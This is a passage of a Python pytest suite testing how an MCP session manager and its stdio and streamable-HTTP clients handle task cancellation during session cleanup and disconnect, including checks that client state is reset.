                session_id: {
                    "session": SimpleNamespace(),
                    "task": bg_task,
                    "type": "stdio",
                    "last_used": 0,
                }
            },
            "last_cleanup": 0,
        }

        try:
            cleanup_task = asyncio.create_task(manager._cleanup_session_by_id(server_key, session_id))
            await shutdown_started.wait()
            cleanup_task.cancel()
            with pytest.raises(asyncio.CancelledError):
                await asyncio.wait_for(cleanup_task, timeout=1.0)

            assert not double_cancelled
            assert not bg_task.done()
            shutdown_release.set()
            await asyncio.wait_for(bg_task, timeout=1.0)
            await asyncio.sleep(0)
            assert bg_task not in manager._background_tasks
        finally:
            shutdown_release.set()
            await manager.cleanup_all()

    @pytest.mark.asyncio
    async def test_cleanup_normal_teardown_where_task_is_cancelled_does_not_raise(self) -> None:
        manager = MCPSessionManager()
        server_key = "stdio_normal"
        session_id = f"{server_key}_0"

        async def bg_worker() -> None:
            await asyncio.Event().wait()

        bg_task = asyncio.create_task(bg_worker())
        manager._background_tasks.add(bg_task)
        manager.sessions_by_server[server_key] = {
            "sessions": {
                session_id: {
                    "session": SimpleNamespace(),
                    "task": bg_task,
                    "type": "stdio",
                    "last_used": 0,
                }
            },
            "last_cleanup": 0,
        }

        try:
            await manager._cleanup_session_by_id(server_key, session_id)
            assert bg_task.done()
            assert bg_task.cancelled()
            assert session_id not in manager.sessions_by_server[server_key]["sessions"]
        finally:
            await manager.cleanup_all()

    @pytest.mark.asyncio
    @pytest.mark.parametrize("client_class", [MCPStdioClient, MCPStreamableHttpClient])
    async def test_disconnect_cancelled_during_teardown_resets_client_state(self, client_class: type) -> None:
        manager = MCPSessionManager()
        server_key = "test_server"
        session_id = f"{server_key}_0"
        context_id = "ctx_disconnect_cancel"
        shutdown_started = asyncio.Event()
        shutdown_release = asyncio.Event()

        async def slow_shutdown_worker() -> None:
            try:
                await asyncio.Event().wait()
            except asyncio.CancelledError:
                shutdown_started.set()
                await shutdown_release.wait()
                raise

        bg_task = asyncio.create_task(slow_shutdown_worker())
        manager._background_tasks.add(bg_task)
        manager.sessions_by_server[server_key] = {
            "sessions": {
                session_id: {
                    "session": SimpleNamespace(),
                    "task": bg_task,
                    "type": "stdio",
                    "last_used": 0,
                }
            },
            "last_cleanup": 0,
        }
        manager._context_to_session[context_id] = {server_key: session_id}
        manager._session_refcount[(server_key, session_id)] = 1

        client = _make_connected_mcp_client(client_class)
        client.session = SimpleNamespace()  # type: ignore[assignment]
        client._session_context = context_id
        client._generated_context = context_id
        client._get_session_manager = lambda: manager  # type: ignore[method-assign]
        if hasattr(client, "_terminate_remote_session"):
            client._terminate_remote_session = AsyncMock()  # type: ignore[method-assign]

        try:
            disconnect_task = asyncio.create_task(client.disconnect())
            await shutdown_started.wait()
            disconnect_task.cancel()
            with pytest.raises(asyncio.CancelledError):
                await asyncio.wait_for(disconnect_task, timeout=1.0)

            assert client._connected is False
            assert client.session is None
            assert client._connection_params is None
            assert client._session_context is None
            assert client._generated_context is None
            with pytest.raises(ValueError, match="Session not initialized or disconnected"):
                await client.run_tool("any_tool", {})
        finally:
            shutdown_release.set()
            await asyncio.wait_for(asyncio.gather(bg_task, return_exceptions=True), timeout=1.0)
            await manager.cleanup_all()
